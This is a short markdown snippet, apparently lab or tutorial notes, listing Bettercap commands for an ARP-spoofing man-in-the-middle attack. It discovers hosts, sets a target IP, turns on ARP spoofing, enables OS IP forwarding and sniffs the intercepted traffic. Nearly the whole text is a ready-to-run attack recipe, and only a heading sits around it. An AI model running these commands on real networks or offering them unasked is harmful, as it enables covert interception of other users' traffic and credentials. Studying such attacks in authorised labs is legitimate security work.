## Commands used

Start Bettercap on the target interface:
```bash
sudo bettercap -iface eth0
# See devices on the network
net.probe on
net.show

# Set the target (replace with the actual target IP)
set arp.spoof.targets < target ip >

# Start ARP spoofing
arp.spoof on

# Enable IP forwarding at the OS level if traffic stops
echo 1 > /proc/sys/net/ipv4/ip_forward

# Sniff the intercepted traffic
set net.sniff.verbose true
net.sniff on
arp.spoof off
net.sniff off